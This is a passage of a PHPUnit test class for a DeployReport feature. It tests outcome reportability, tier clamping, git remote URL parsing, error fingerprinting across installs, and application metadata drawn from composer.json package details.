        $this->assertTrue(DeployReport::isReportable(DeployReport::OUTCOME_SUCCESS));
        // The customer stopping their own deploy is not an outcome of one.
        $this->assertFalse(DeployReport::isReportable(DeployReport::OUTCOME_CANCELLED));
    }

    public function test_tier_is_clamped_into_range(): void
    {
        $this->assertSame(DeployReport::TIER_METADATA, DeployReport::clampTier(-4));
        $this->assertSame(DeployReport::TIER_LOG, DeployReport::clampTier(99));
    }

    public function test_parses_scp_style_and_https_remotes(): void
    {
        $this->assertSame(
            ['host' => 'github.com', 'path' => 'owner/repo'],
            DeployReport::parseRepoUrl('git@github.com:owner/repo.git')
        );
        $this->assertSame(
            ['host' => 'github.com', 'path' => 'owner/repo'],
            DeployReport::parseRepoUrl('https://github.com/owner/repo')
        );
        $this->assertNull(DeployReport::parseRepoUrl('not a url'));
    }

    public function test_two_installs_hitting_the_same_bug_share_a_fingerprint(): void
    {
        $one = DeployReport::build($this->input(['install_id' => 'install-a', 'username' => 'aaa1']));
        $two = DeployReport::build($this->input(['install_id' => 'install-b', 'username' => 'bbb2']));

        $this->assertSame($one['fingerprint'], $two['fingerprint']);
        $this->assertNotSame($one['account'], $two['account']);
    }

    public function test_says_which_application_failed_when_a_package_file_named_one(): void
    {
        $report = DeployReport::build($this->input([
            'packages' => [
                new AppPackage(
                    ecosystem: 'php',
                    file: 'composer.json',
                    name: 'getgrav/grav',
                    nameSource: 'composer.json name',
                    frameworks: [new Framework('laravel', 'Laravel', '^11.0', '11.9.2', 'composer.lock')],
                    dependencyCounts: ['require' => 12],
                    platform: ['php' => '^8.2', 'ext-gd' => '*']
                ),
            ],
        ]));

        $this->assertSame('getgrav/grav', $report['app']['name']);
        $this->assertSame('php', $report['app']['ecosystem']);
        $this->assertSame(11, $report['app']['frameworks'][0]['major']);
        $this->assertSame('^8.2', $report['app']['platform']['php']);
    }

    public function test_a_project_no_reader_recognises_carries_no_app_key(): void
    {
        $this->assertArrayNotHasKey('app', DeployReport::build($this->input()));
        $this->assertArrayNotHasKey('app', DeployReport::build($this->input(['packages' => []])));
    }

    public function test_ignores_anything_in_packages_that_is_not_a_package(): void
    {
        $report = DeployReport::build($this->input(['packages' => ['composer.json', null, 42]]));

        $this->assertArrayNotHasKey('app', $report);
    }
}
